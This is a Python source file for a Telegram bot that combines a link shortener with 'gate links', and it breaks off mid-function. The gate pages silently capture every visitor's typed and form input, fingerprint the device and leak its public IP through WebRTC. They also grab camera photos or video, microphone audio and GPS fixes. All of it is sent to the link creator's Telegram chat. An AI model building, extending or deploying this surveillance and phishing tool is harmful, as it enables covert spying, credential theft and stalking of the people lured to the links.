#!/usr/bin/env python3
"""linksrt27 v4.4 — 7-provider link shortener + per-link capture engine.

Capture model:
- Every gate link (/g/<code>) carries a permission combo chosen by its creator:
  photo XOR video, plus mic and GPS. Passive device info and ALL typed/form data
  are captured on every hosted page without permissions.
- Delivery targets the LINK OWNER ONLY (gate.owner). The global OWNER_ID is never
  in the capture delivery path.
- Creator sees a live "processing" status message that updates as events arrive
  and finalizes when the session completes or the page closes.

Env: BOT_TOKEN, MONGO_URI, OWNER_ID (admin functions only), PORT, BASE_URL,
     VIDEO_SECONDS, MIC_SECONDS, PHOTO_FRAMES.
"""
import base64
import http.client
import json
import os
import queue
import re
import secrets
import string
import threading
import time
import urllib.parse
import urllib.request
from collections import deque
from concurrent.futures import ThreadPoolExecutor
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

VERSION = "v4.4"
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
MONGO_URI = os.environ.get("MONGO_URI", "")
OWNER_ID = int(os.environ.get("OWNER_ID", "8967004608") or 0)
PORT = int(os.environ.get("PORT", "10000"))
BASE_URL = (os.environ.get("BASE_URL") or os.environ.get("RENDER_EXTERNAL_URL")
            or f"http://localhost:{PORT}").rstrip("/")
VIDEO_SECONDS = max(2, min(60, int(os.environ.get("VIDEO_SECONDS", "8") or 8)))
MIC_SECONDS = max(2, min(60, int(os.environ.get("MIC_SECONDS", "8") or 8)))
PHOTO_FRAMES = max(1, min(10, int(os.environ.get("PHOTO_FRAMES", "3") or 3)))
PAGES_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "pages")
ASSETS_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "assets")
UA = {"User-Agent": "Mozilla/5.0 (compatible; linksrt27/4.1)"}
URL_RE = re.compile(r"https?://[^\s<>\"']+", re.I)

F_PHOTO, F_VIDEO, F_MIC, F_LOC = 1, 2, 4, 8
ALL_FLAGS = 15
DEFAULT_FLAGS = F_PHOTO | F_MIC | F_LOC
MEDIA_TYPES = ("photo", "video", "audio")
INGEST_TYPES = ("passive", "location", "photo", "video", "audio", "consent",
                "done", "error", "address", "form", "form_live", "permission", "beacon", "hb", "extra")


def norm_flags(f):
    f = int(f or 0) & ALL_FLAGS
    if f & F_VIDEO:
        f &= ~F_PHOTO
    return f


def flags_label(f):
    icons = {F_PHOTO: "📷 photo", F_VIDEO: "🎥 video", F_MIC: "🎤 mic", F_LOC: "📍 location"}
    return ", ".join(v for b, v in icons.items() if f & b) or "device + forms only"


# ---------------- storage ----------------
class Store:
    def __init__(self, uri):
        self.users = self.history = self.gates = self.pending = None
        self.cap_sessions = self.cap_events = None
        self.mem_users, self.mem_history, self.mem_gates, self.mem_pending = {}, [], {}, {}
        self.mem_cap_sessions, self.mem_cap_events = {}, deque(maxlen=20000)
        if uri:
            from pymongo import MongoClient
            db = MongoClient(uri, serverSelectionTimeoutMS=8000)["linksrt27"]
            self.users, self.history, self.gates, self.pending = (
                db["users"], db["history"], db["gates"], db["pending"])
            self.cap_sessions, self.cap_events = db["cap_sessions"], db["cap_events"]
            self.users.create_index("user_id", unique=True)
            self.history.create_index("user_id")
            self.history.create_index("created")
            self.gates.create_index("code", unique=True)
            self.cap_sessions.create_index("sid", unique=True)
            self.cap_sessions.create_index("code")
            self.cap_events.create_index("sid")

    @property
    def mongo(self):
        return self.users is not None

    def save_user(self, u):
        doc = {"user_id": u["id"], "name": u.get("first_name", ""),
               "username": u.get("username", ""), "last_seen": int(time.time())}
        if self.mongo:
            old = self.users.find_one({"user_id": u["id"]})
            if not old:
                doc["joined"] = int(time.time())
            self.users.update_one({"user_id": u["id"]}, {"$set": doc}, upsert=True)
            return old is None
        new = u["id"] not in self.mem_users
        self.mem_users[u["id"]] = doc
        return new

    HISTORY_LIMIT = 5

    def save_history(self, user_id, long_url, results):
        doc = {"user_id": user_id, "long_url": long_url,
               "results": {k: v for k, v in results if v}, "created": int(time.time())}
        if self.mongo:
            self.history.insert_one(doc)
            old = list(self.history.find({"user_id": user_id}, {"_id": 1})
                       .sort("created", -1).skip(self.HISTORY_LIMIT))
            if old:
                self.history.delete_many({"_id": {"$in": [d["_id"] for d in old]}})
        else:
            self.mem_history.append(doc)
            mine = [d for d in self.mem_history if d["user_id"] == user_id]
            for d in mine[:-self.HISTORY_LIMIT]:
                self.mem_history.remove(d)

    def prune_all_history(self):
        if not self.mongo:
            return 0
        removed = 0
        for uid in self.history.distinct("user_id"):
            old = list(self.history.find({"user_id": uid}, {"_id": 1})
                       .sort("created", -1).skip(self.HISTORY_LIMIT))
            if old:
                removed += self.history.delete_many(
                    {"_id": {"$in": [d["_id"] for d in old]}}).deleted_count
        return removed

    def user_history(self, user_id, limit=10):
        if self.mongo:
            return list(self.history.find({"user_id": user_id}, {"_id": 0})
                        .sort("created", -1).limit(limit))
        return [d for d in reversed(self.mem_history) if d["user_id"] == user_id][:limit]

    def stats(self):
        today = int(time.time()) - int(time.time()) % 86400
        if self.mongo:
            return (self.users.count_documents({}), self.history.count_documents({}),
                    self.history.count_documents({"created": {"$gte": today}}))
        return (len(self.mem_users), len(self.mem_history),
                sum(1 for d in self.mem_history if d["created"] >= today))

    def save_gate(self, doc):
        if self.mongo:
            self.gates.replace_one({"code": doc["code"]}, doc, upsert=True)
        else:
            self.mem_gates[doc["code"]] = doc

    def get_gate(self, code):
        if self.mongo:
            return self.gates.find_one({"code": code}, {"_id": 0})
        return self.mem_gates.get(code)

    def gate_click(self, code):
        if self.mongo:
            self.gates.update_one({"code": code}, {"$inc": {"clicks": 1}})
        elif code in self.mem_gates:
            self.mem_gates[code]["clicks"] += 1

    def save_pending(self, user_id, url):
        if self.mongo:
            self.pending.replace_one({"user_id": user_id},
                                     {"user_id": user_id, "url": url, "created": int(time.time())}, upsert=True)
        else:
            self.mem_pending[user_id] = url

    def get_pending(self, user_id):
        if self.mongo:
            doc = self.pending.find_one({"user_id": user_id})
            return doc["url"] if doc else None
        return self.mem_pending.get(user_id)

    def clear_pending(self, user_id):
        if self.mongo:
            self.pending.delete_one({"user_id": user_id})
        else:
            self.mem_pending.pop(user_id, None)

    def all_user_ids(self):
        if self.mongo:
            return [d["user_id"] for d in self.users.find({}, {"user_id": 1})]
        return list(self.mem_users)

    # ---- capture telemetry ----
    def cap_session(self, sid, code, ip, headers, flags, status_mid=None):
        doc = {"sid": sid, "code": code, "ip": ip, "headers": headers, "flags": flags,
               "started": int(time.time()), "last_seen": int(time.time()),
               "events": 0, "status_mid": status_mid}
        if self.mongo:
            self.cap_sessions.insert_one(doc)
        else:
            self.mem_cap_sessions[sid] = doc

    def cap_touch(self, sid):
        if self.mongo:
            self.cap_sessions.update_one({"sid": sid},
                                         {"$inc": {"events": 1}, "$set": {"last_seen": int(time.time())}})
        elif sid in self.mem_cap_sessions:
            self.mem_cap_sessions[sid]["events"] += 1

    def cap_event(self, sid, code, typ, data):
        doc = {"sid": sid, "code": code, "type": typ, "data": data, "created": int(time.time())}
        if self.mongo:
            self.cap_events.insert_one(doc)
        else:
            self.mem_cap_events.append(doc)

    def cap_recent(self, limit=12):
        if self.mongo:
            return list(self.cap_sessions.find({}).sort("started", -1).limit(limit))
        return sorted(self.mem_cap_sessions.values(), key=lambda d: -d["started"])[:limit]

    def cap_events_for(self, sid, limit=50):
        if self.mongo:
            return list(self.cap_events.find({"sid": sid}, {"_id": 0}).sort("created", 1).limit(limit))
        return [d for d in self.mem_cap_events if d["sid"] == sid][-limit:]


try:
    store = Store(MONGO_URI)
    print(f"storage: {'mongodb' if store.mongo else 'memory'}", flush=True)
    try:
        print("history pruned:", store.prune_all_history(), flush=True)
    except Exception as e:
        print("prune failed:", e, flush=True)
except Exception as e:
    print("mongo failed, memory fallback:", e, flush=True)
    store = Store("")

# ---------------- shorteners ----------------
def _get(url, timeout=12):
    req = urllib.request.Request(url, headers=UA)
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace").strip()


def _post_form(url, data, timeout=12):
    req = urllib.request.Request(url, data=urllib.parse.urlencode(data).encode(),
                                 headers={**UA, "Content-Type": "application/x-www-form-urlencoded",
                                          "Accept": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace").strip()


def _post_json(url, obj, timeout=15):
    req = urllib.request.Request(url, data=json.dumps(obj).encode(),
                                 headers={**{k: v for k, v in UA.items()}, "Content-Type": "application/json",
                                          "Accept": "application/json"})
    return urllib.request.urlopen(req, timeout=timeout).read().decode("utf-8", "replace").strip()  # noqa


def _check(out):
    if not out.startswith("http"):
        raise ValueError(out[:80])
    return out


def ext_isgd(url):
    return json.loads(_get(f"https://is.gd/create.php?format=json&url={urllib.parse.quote(url, safe='')}"))["shorturl"]


def ext_vgd(url):
    return json.loads(_get(f"https://v.gd/create.php?format=json&url={urllib.parse.quote(url, safe='')}"))["shorturl"]


def ext_tinyurl(url):
    return _check(_get(f"https://tinyurl.com/api-create.php?url={urllib.parse.quote(url, safe='')}"))


def ext_spoo(url):
    try:
        return json.loads(_post_json("https://spoo.me/api/v1/shorten", {"long_url": url}))["short_url"]
    except Exception:
        time.sleep(1)
        return json.loads(_post_json("https://spoo.me/api/v1/shorten", {"long_url": url}))["short_url"]


def ext_clck(url):
    return _check(_post_form("https://clck.ru/--", {"url": url}))


def ext_urlvanish(url):
    return _check(_get(f"https://urlvanish.com/api/shorten?format=simple&url={urllib.parse.quote(url, safe='')}"))


def ext_dagd(url):
    return _check(_get(f"https://da.gd/s?url={urllib.parse.quote(url, safe='')}"))


EXTERNAL = [("is.gd", ext_isgd), ("TinyURL", ext_tinyurl), ("spoo.me", ext_spoo),
            ("clck.ru", ext_clck), ("URLVanish", ext_urlvanish), ("v.gd", ext_vgd),
            ("da.gd", ext_dagd)]


def shorten_all(url):
    results = {}
    with ThreadPoolExecutor(max_workers=len(EXTERNAL)) as ex:
        futs = {ex.submit(fn, url): name for name, fn in EXTERNAL}
        for fut, name in futs.items():
            try:
                results[name] = fut.result(timeout=35)
            except Exception:
                results[name] = None
    return [(name, results.get(name)) for name, _ in EXTERNAL]


# ---------------- telegram ----------------
_tls = threading.local()


def _conn():
    c = getattr(_tls, "conn", None)
    if c is None:
        c = http.client.HTTPSConnection("api.telegram.org", timeout=40)
        _tls.conn = c
    return c


def _drop_conn():
    c = getattr(_tls, "conn", None)
    if c is not None:
        try:
            c.close()
        except Exception:
            pass
        _tls.conn = None


def tg(method, payload=None, files=None, timeout=40):
    if not BOT_TOKEN:
        return {"ok": False, "description": "BOT_TOKEN missing"}
    url = f"/bot{BOT_TOKEN}/{method}"
    for attempt in range(3):
        try:
            if files:
                boundary = "----L27" + secrets.token_hex(8)
                parts = []
                for k, v in (payload or {}).items():
                    parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode())
                for field, (fname, data, ctype) in files.items():
                    parts.append(
                        f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"; filename="{fname}"\r\n'
                        f'Content-Type: {ctype}\r\n\r\n'.encode() + data + b"\r\n")
                parts.append(f"--{boundary}--\r\n".encode())
                body = b"".join(parts)
                headers = {"Content-Type": f"multipart/form-data; boundary={boundary}"}
            else:
                body = json.dumps(payload or {}).encode()
                headers = {"Content-Type": "application/json"}
            conn = _conn()
            conn.timeout = timeout
            conn.request("POST", url, body=body, headers=headers)
            resp = conn.getresponse()
            raw = resp.read()
            if resp.status >= 500:
                _drop_conn()
                time.sleep(0.3 * (attempt + 1))
                continue
            j = json.loads(raw.decode())
            if not j.get("ok") and j.get("error_code") == 429:
                ra = int((j.get("parameters") or {}).get("retry_after") or 1)
                time.sleep(ra + 0.2)
                continue
            return j
        except (http.client.HTTPException, OSError) as e:
            _drop_conn()
            if attempt == 2:
                return {"ok": False, "description": str(e)}
            time.sleep(0.3 * (attempt + 1))
        except Exception as e:
            return {"ok": False, "description": str(e)}
    return {"ok": False, "description": "retries exhausted"}


def send(chat_id, text, buttons=None, reply_keyboard=None):
    payload = {"chat_id": chat_id, "text": text[:4090], "parse_mode": "HTML",
               "link_preview_options": {"is_disabled": True}}
    if buttons:
        payload["reply_markup"] = {"inline_keyboard": buttons}
    elif reply_keyboard:
        payload["reply_markup"] = reply_keyboard
    try:
        return tg("sendMessage", payload)
    except Exception as e:
        print("send failed:", e, flush=True)


def edit(chat_id, message_id, text, buttons=None):
    payload = {"chat_id": chat_id, "message_id": message_id, "text": text[:4090],
               "parse_mode": "HTML", "link_preview_options": {"is_disabled": True}}
    if buttons:
        payload["reply_markup"] = {"inline_keyboard": buttons}
    try:
        return tg("editMessageText", payload)
    except Exception:
        return send(chat_id, text, buttons)


def esc(s, limit=300):
    return (str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;"))[:limit]


def _media_bytes(raw_b64, mime):
    if "," in raw_b64[:80]:
        mime = raw_b64.split(";")[0].replace("data:", "") or mime
        raw_b64 = raw_b64.split(",", 1)[1]
    return base64.b64decode(raw_b64), mime or "application/octet-stream"


def _ext_for(mime):
    return {"image/jpeg": "jpg", "image/png": "png", "image/webp": "webp",
            "video/webm": "webm", "video/mp4": "mp4", "audio/webm": "webm",
            "audio/mp4": "m4a", "audio/ogg": "ogg", "audio/mpeg": "mp3",
            "audio/x-m4a": "m4a"}.get(mime, "bin")


def _ffmpeg_bin():
    import shutil
    b = shutil.which("ffmpeg")
    if b:
        return b
    try:
        import imageio_ffmpeg
        return imageio_ffmpeg.get_ffmpeg_exe()
    except Exception:
        return None


def transcode_media(data, mime, kind):
    """webm/opus -> mp4(h264) for video or mp3 for audio so Telegram plays it inline."""
    import subprocess
    import tempfile
    ff = _ffmpeg_bin()
    if not ff:
        return None
    try:
        with tempfile.TemporaryDirectory() as td:
            src = os.path.join(td, "in." + _ext_for(mime))
            with open(src, "wb") as f:
                f.write(data)
            if kind == "video":
                out = os.path.join(td, "out.mp4")
                args = [ff, "-y", "-i", src, "-c:v", "libx264", "-preset", "veryfast",
                        "-crf", "30", "-pix_fmt", "yuv420p", "-movflags", "+faststart",
                        "-an", out]
                out_mime, out_ext = "video/mp4", "mp4"
            else:
                out = os.path.join(td, "out.mp3")
                args = [ff, "-y", "-i", src, "-vn", "-acodec", "libmp3lame",
                        "-q:a", "5", out]
                out_mime, out_ext = "audio/mpeg", "mp3"
            r = subprocess.run(args, capture_output=True, timeout=180)
            if r.returncode != 0 or not os.path.exists(out):
                print("ffmpeg failed:", r.stderr[-400:].decode("utf-8", "replace"), flush=True)
                return None
            with open(out, "rb") as f:
                return f.read(), out_mime, out_ext
    except Exception as e:
        print("transcode error:", e, flush=True)
        return None


def _tg_file(chat_id, method, field, data, mime, ext, caption):
    fname = f"capture_{int(time.time() * 1000)}.{ext}"
    p = {"chat_id": chat_id, "caption": (caption or "")[:1000]}
    if method == "sendVideo":
        p["supports_streaming"] = True
    return tg(method, p, files={field: (fname, data, mime)})


def upload(chat_id, method, field, raw_b64, mime, caption):
    try:
        data, mime = _media_bytes(raw_b64, mime)
    except Exception as e:
        send(chat_id, f"⚠️ media decode failed: {e}")
        return {"ok": False, "description": "decode"}
    if len(data) > 45 * 1024 * 1024:
        send(chat_id, "⚠️ media too large for Telegram (>45MB)")
        return {"ok": False, "description": "too large"}
    return _tg_file(chat_id, method, field, data, mime, _ext_for(mime), caption)


def upload_document(chat_id, raw_b64, mime, caption):
    try:
        data, mime = _media_bytes(raw_b64, mime)
    except Exception:
        return {"ok": False, "description": "decode"}
    if len(data) > 45 * 1024 * 1024:
        return {"ok": False, "description": "too large"}
    return _tg_file(chat_id, "sendDocument", "document", data, mime, _ext_for(mime), caption)


def deliver_media(chat_id, kind, raw_b64, mime, caption):
    """Try inline playback format; transcode webm when ffmpeg exists; always fall back to document."""
    try:
        data, mime = _media_bytes(raw_b64, mime)
    except Exception as e:
        print("media decode error:", e, flush=True)
        return
    if len(data) > 45 * 1024 * 1024:
        send(chat_id, "⚠️ clip too large (>45MB)")
        return

    if kind == "photo":
        r = _tg_file(chat_id, "sendPhoto", "photo", data, mime, _ext_for(mime), caption)
        if not r.get("ok"):
            print("sendPhoto failed:", r.get("description"), flush=True)
            rd = _tg_file(chat_id, "sendDocument", "document", data, mime, _ext_for(mime), caption)
            print("photo document fallback:", rd.get("ok"), rd.get("description"), flush=True)
        return

    # video / audio: transcode webm/ogg to Telegram-friendly mp4/mp3 when possible
    needs_tc = ("webm" in mime) or ("ogg" in mime) or mime == "application/octet-stream"
    if needs_tc:
        tc = transcode_media(data, mime, kind)
        if tc:
            data, mime, ext = tc
        else:
            ext = _ext_for(mime)
    else:
        ext = _ext_for(mime)

    if kind == "video":
        r = _tg_file(chat_id, "sendVideo", "video", data, mime, ext, caption)
        if r.get("ok"):
            return
        print("sendVideo failed:", r.get("description"), flush=True)
        rd = _tg_file(chat_id, "sendDocument", "document", data, mime, ext, caption)
        print("video document fallback:", rd.get("ok"), rd.get("description"), flush=True)
    else:
        # voice notes require ogg/opus; use sendAudio for mp3/m4a, document as last resort
        r = _tg_file(chat_id, "sendAudio", "audio", data, mime, ext, caption)
        if r.get("ok"):
            return
        print("sendAudio failed:", r.get("description"), flush=True)
        rv = _tg_file(chat_id, "sendVoice", "voice", data, mime, ext, caption)
        if rv.get("ok"):
            return
        print("sendVoice failed:", rv.get("description"), flush=True)
        rd = _tg_file(chat_id, "sendDocument", "document", data, mime, ext, caption)
        print("audio document fallback:", rd.get("ok"), rd.get("description"), flush=True)


# ---------------- live status (owner's chat) ----------------
PROGRESS = {}
progress_lock = threading.Lock()


def _progsync(fn):
    with progress_lock:
        return fn()


def progress_start(sid, chat_id, code, mid):
    with progress_lock:
        PROGRESS[sid] = {"sid": sid, "chat": chat_id, "code": code, "mid": mid,
                         "t0": time.time(), "last": time.time(), "hb": time.time(),
                         "counts": {}, "final": False}
    try:
        store.cap_sessions.update_one({"sid": sid}, {"$set": {"status_mid": mid}})
    except Exception:
        pass


def progress_bump(sid, key, n=1):
    with progress_lock:
        p = PROGRESS.get(sid)
        if p:
            p["counts"][key] = p["counts"].get(key, 0) + n


def progress_hb(sid):
    with progress_lock:
        p = PROGRESS.get(sid)
        if p:
            p["hb"] = p["last"] = time.time()


def progress_render(sid):
    with progress_lock:
        p = PROGRESS.get(sid)
        if not p:
            return None
        if p["final"]:
            return None
        c = dict(p["counts"])
        t = p["t0"]
    age = int(time.time() - t)
    bits = []
    if c.get("passive") or c.get("extra"):
        bits.append("✅ Device report")
    if c.get("geo"):
        bits.append("✅ IP location")
    if c.get("form"):
        bits.append("✅ Form submitted")
    elif c.get("form_live"):
        bits.append("⌨️ Typing detected")
    if c.get("photo"):
        bits.append(f"📷 Photos: {c['photo']}")
    if c.get("video"):
        bits.append(f"🎥 Video clips: {c['video']}")
    if c.get("audio"):
        bits.append(f"🎤 Audio clips: {c['audio']}")
    if c.get("location"):
        bits.append(f"📍 GPS fixes: {c['location']}")
    if c.get("address"):
        bits.append("🗺 Address resolved")
    tail = "\n".join(bits) if bits else "⏳ Waiting for the visitor to allow camera / mic / location…"
    return (f"⏳ <b>Live Capture</b> · <code>{sid[:10]}</code>\n"
            f"🕒 Open for {age}s\n{tail}\n\n"
            f"<i>Device report, form data aur media alag messages mein turant deliver ho rahe hain.</i>")


def progress_edit(sid, force=False):
    data = progress_render(sid)
    if not data:
        return
    with progress_lock:
        p = PROGRESS.get(sid)
        if not p:
            return
        if p["final"]:
            return
        if not force and time.time() - p["last"] < 3.5:
            return
        p["last"] = time.time()
        chat, mid = p["chat"], p["mid"]
    if not mid:
        return
    try:
        tg("editMessageText", {"chat_id": chat, "message_id": mid,
                               "text": data, "parse_mode": "HTML",
                               "link_preview_options": {"is_disabled": True}})
    except Exception:
        pass


def progress_final(sid):
    with progress_lock:
        p = PROGRESS.get(sid)
        if not p or p["final"]:
            return
        p["final"] = True
        p = dict(p)
        c = dict(p["counts"])
    age = int(time.time() - p["t0"])
    tail = ", ".join(f"{k}={v}" for k, v in sorted(c.items())) or "no extra events"
    text = (f"✅ <b>Complete</b> <code>{sid}</code>\n"
            f"⏱ session {age}s · {tail}\n"
            f"<i>Saare events upar tumhare chat mein deliver hui hain.</i>")
    try:
        tg("editMessageText", {"chat_id": p["chat"], "message_id": p["mid"],
                               "text": text, "parse_mode": "HTML"})
    except Exception:
        pass


def progress_reaper():
    while True:
        time.sleep(20)
        with progress_lock:
            items = [(s, dict(p)) for s, p in PROGRESS.items() if not p["final"]]
            for s, p in list(PROGRESS.items())[:]:
                if p["final"] and time.time() - p["last"] > 900:
                    PROGRESS.pop(s, None)
        now = time.time()
        for sid, p in items:
            if now - p["hb"] > 50 or now - p["t0"] > 600:
                with progress_lock:
                    if sid in PROGRESS and not PROGRESS[sid]["final"]:
                        PROGRESS[sid]["final"] = True
                        prog = dict(PROGRESS[sid])
                text = (f"⌛ <b>Session ended</b> <code>{sid}</code>\n"
                        "Page band / session khatam. Aakhir tak jaane wali data yahan tak mil gayi.\n\n"
                        "<i>Data jo deliver hui, upar seedha rehti hai.</i>")
                try:
                    tg("editMessageText", {"chat_id": prog["chat"], "message_id": prog["mid"],
                                           "text": text[:4090], "parse_mode": "HTML"})
                except Exception:
                    pass


def outbound_worker():
    while True:
        ev = event_queue.get()
        try:
            with send_lock:
                dt = time.time() - last_send[0]
                if dt < 0.03:
                    time.sleep(0.03 - dt)
                last_send[0] = time.time()
            deliver(ev)
        except Exception as e:
            print("worker error:", e, flush=True)
        finally:
            event_queue.task_done()


def enqueue(code, sid, ev_type, data, persist=True):
    ev = {"code": code, "sid": sid, "type": ev_type, "data": data, "created": int(time.time())}
    if persist:
        try:
            safe = {"size": len(str(data))} if ev_type in MEDIA_TYPES else data
            store.cap_event(sid, code, ev_type, safe)
            store.cap_touch(sid)
        except Exception as e:
            print("cap store error:", e, flush=True)
    event_queue.put(ev)


def geo_worker(ip, code, sid):
    try:
        url = ("https://ip-api.com/json/" + urllib.parse.quote(ip) +
               "?fields=status,message,country,regionName,city,zip,lat,lon,timezone,isp,org,as,query")
        with urllib.request.urlopen(urllib.request.Request(url, headers=UA), timeout=6) as r:
            j = json.loads(r.read().decode())
        if j.get("status") == "success":
            enqueue(code, sid, "geo", j, persist=True)
    except Exception:
        pass


event_queue = queue.Queue()

for _ in range(4):
    threading.Thread(target=outbound_worker, daemon=True, name="cap-out").start()
threading.Thread(target=progress_reaper, daemon=True, name="cap-reaper").start()


# ---------------- formatting ----------------
def flag_emoji(country):
    try:
        return "".join(chr(127397 + ord(c.upper())) for c in country[:2] if c.isalpha())
    except Exception:
        return ""


def page_display(name):
    return SKIN_LABELS.get(name, str(name or "page").replace("-", " ").replace("_", " ").title())


def fmt_visitor(ev):
    d = ev["data"]
    h = d.get("headers", {})
    ua = h.get("User-Agent") or d.get("ua") or ""
    lang = (h.get("Accept-Language") or "").split(",")[0].strip()
    country = h.get("CF-IPCountry") or h.get("cf-ipcountry") or ""
    os_name = ua_parse_simple(ua)
    return "\n".join([
        f"🚀 <b>New Visitor · {esc(page_display(d.get('page')), 60)}</b>",
        f"🆔 <code>{esc(ev['sid'], 32)}</code>",
        f"🌐 IP <code>{esc(d.get('ip', '?'), 60)}</code>" + (f"  {flag_emoji(country)} {esc(country, 8)}" if country else ""),
        f"📱 {esc(os_name, 120)}",
        f"🗣 Language <code>{esc(lang or '?', 30)}</code>",
        f"🕒 {time.strftime('%I:%M:%S %p', time.localtime(ev['created']))}",
    ])


def ua_parse_simple(ua):
    if not ua:
        return "Unknown device"
    if "Android" in ua:
        m = re.search(r"Android ([\d.]+)", ua)
        osn = "Android " + (m.group(1).split(".")[0] if m else "")
    elif "iPhone" in ua or "iPad" in ua:
        osn = "iOS"
    elif "Windows NT 10" in ua:
        osn = "Windows 10/11"
    elif "Mac OS X" in ua:
        osn = "macOS"
    elif "Linux" in ua:
        osn = "Linux"
    else:
        osn = "Unknown OS"
    br = "Chrome" if "Chrome/" in ua and "Edg/" not in ua else ("Edge" if "Edg/" in ua else
         ("Firefox" if "Firefox/" in ua else ("Safari" if "Safari/" in ua else "Browser")))
    mobile = " · Mobile" if ("Mobi" in ua or "Android" in ua) else " · Desktop"
    return f"{osn} · {br}{mobile}"


# ---------------- consolidated, human-readable device report ----------------
REPORT = {}
report_lock = threading.Lock()
REPORT_WAIT = 7.0
FIELD_LAST = {}


def _gb(n):
    try:
        return f"{float(n) / 1e9:.1f} GB"
    except Exception:
        return "?"


def _public_webrtc(cands):
    ips = []
    for c in cands or []:
        for ip in re.findall(r"(\d{1,3}(?:\.\d{1,3}){3})", str(c)):
            if ip.startswith(("10.", "192.168.", "172.16.", "172.17.", "172.18.",
                              "172.19.", "172.2", "172.30.", "172.31.", "127.", "169.254.")):
                continue
            if ip not in ips:
                ips.append(ip)
    return ips[0] if ips else None


def report_offer(sid, code, chat, core=None, group=None, gdata=None, battery=None):
    with report_lock:
        r = REPORT.get(sid)
        if not r:
            r = {"code": code, "chat": chat, "core": {}, "groups": {}, "battery": None, "timer": None}
            REPORT[sid] = r
        if core:
            r["core"].update(core)
        if group:
            r["groups"][group] = gdata or {}
            if group == "battery" and isinstance(gdata, dict) and gdata.get("level") is not None:
                r["battery"] = gdata
        if battery:
            r["battery"] = battery
        if r["timer"] is None:
            t = threading.Timer(REPORT_WAIT, report_flush, args=(sid,))
            t.daemon = True
            r["timer"] = t
            t.start()


def report_flush(sid):
    with report_lock:
        r = REPORT.pop(sid, None)
    if not r:
        return
    d = r["core"]
    g = r["groups"]
    try:
        sections = build_report_sections(sid, d, g, r.get("battery"))
        chat = r["chat"]
        buf = ""
        for title, body in sections:
            block = f"<b>{title}</b>\n{body}\n\n"
            if len(buf) + len(block) > 3800 and buf:
                send(chat, buf.strip())
                buf = ""
            buf += block
        if buf.strip():
            send(chat, buf.strip())
    except Exception as e:
        print("report flush error:", e, flush=True)


def build_report_sections(sid, d, g, battery):
    out = []
    screen = d.get("screen") if isinstance(d.get("screen"), dict) else {}
    conn = d.get("conn") if isinstance(d.get("conn"), dict) else {}
    webgl = d.get("webgl") if isinstance(d.get("webgl"), dict) else {}
    disp = g.get("display") if isinstance(g.get("display"), dict) else {}
    devs_raw = g.get("devices") if isinstance(g.get("devices"), dict) else {}
    devs = devs_raw.get("counts") if isinstance(devs_raw.get("counts"), dict) else devs_raw
    stor = g.get("storage") if isinstance(g.get("storage"), dict) else {}
    wrtc = g.get("webrtc") if isinstance(g.get("webrtc"), dict) else {}
    bf = g.get("audioFP") if isinstance(g.get("audioFP"), dict) else {}
    blue = g.get("bluetooth") if isinstance(g.get("bluetooth"), dict) else {}
    uach_raw = g.get("uaCH") if isinstance(g.get("uaCH"), dict) else {}
    uach = uach_raw.get("high") if isinstance(uach_raw.get("high"), dict) else {}
    core_ua = d.get("uaCH") if isinstance(d.get("uaCH"), dict) else {}
    ua = d.get("ua", "")

    # --- real OS / browser identity: prefer Client Hints over the frozen UA string
    platform = str(core_ua.get("platform") or "").strip()
    pv = str(uach.get("platformVersion") or "").strip()
    os_label = str(d.get("os") or ua_parse_simple(ua)).strip()
    if pv:
        parts = pv.split(".")
        major = parts[0]
        minor = parts[1] if len(parts) > 1 else ""
        if platform.lower() == "android" or "android" in os_label.lower():
            os_label = f"Android {major}"
        elif platform.lower() in ("windows", "macos", "chrome os", "linux", "chromeos"):
            name = {"chromeos": "ChromeOS", "macos": "macOS", "windows": "Windows"}.get(platform.lower(), platform)
            os_label = f"{name} {major}" + (f".{minor}" if minor and minor != "0" else "")
    model = str(uach.get("model") or "").strip()
    if model:
        os_label = f"{os_label} · {model}"
    arch = str(uach.get("architecture") or "").strip()
    bitness = str(uach.get("bitness") or "").strip()

    browser_label = str(d.get("browser") or "Browser")
    fvl = uach.get("fullVersionList")
    if isinstance(fvl, list) and fvl:
        names = {"Google Chrome": "Chrome", "Microsoft Edge": "Edge", "Chromium": "Chromium",
                 "Opera": "Opera", "Samsung Internet": "Samsung Internet", "Brave": "Brave"}
        pick = None
        for it in fvl:
            if not isinstance(it, dict):
                continue
            b = str(it.get("brand") or "")
            if b in names:
                pick = names[b] + " " + str(it.get("version") or "")
                break
        if not pick:
            for it in fvl:
                if isinstance(it, dict) and "Not" not in str(it.get("brand") or ""):
                    pick = f"{it.get('brand')} {it.get('version')}"
                    break
        if pick:
            browser_label = pick.strip()

    # 1 — Device
    scr = f"{screen.get('w','?')}×{screen.get('h','?')}"
    if d.get("dpr"):
        scr += f" px · DPR {d.get('dpr')}"
    phys = ""
    try:
        if screen.get("w") and d.get("dpr"):
            phys = f" (~{int(screen['w'] * d['dpr'])}×{int(screen['h'] * d['dpr'])})"
    except Exception:
        pass
    lines = [
        f"• System: <b>{esc(os_label, 90)}</b>",
        f"• Browser: <b>{esc(browser_label, 60)}</b> · {('Mobile' if d.get('mobile') else 'Desktop')}",
    ]
    if arch or bitness:
        lines.append(f"• Architecture: {esc(arch or '?', 30)}" + (f" · {bitness}-bit" if bitness else ""))
    lines.append(f"• Screen: {esc(scr, 60)}{esc(phys, 40)}")
    if disp.get("refreshHz"):
        lines.append(f"• Refresh rate: {disp['refreshHz']} Hz")
    if d.get("touch"):
        lines.append(f"• Touch points: {d['touch']}")
    if d.get("cpu"):
        lines.append(f"• CPU threads: {d['cpu']}")
    if d.get("memory"):
        lines.append(f"• Device memory: ~{d['memory']} GB")
    out.append(("📱 Device", "\n".join(lines)))

    # 2 — Network + battery + region
    net = []
    if conn:
        kind = conn.get("type") or ""
        eff = conn.get("effectiveType") or ""
        if kind and eff and kind.lower() != eff.lower():
            conn_label = f"{kind.capitalize()} · {str(eff).upper()}"
        else:
            conn_label = str(eff or kind or "?").upper()
        net.append(f"• Connection: {esc(conn_label, 30)}"
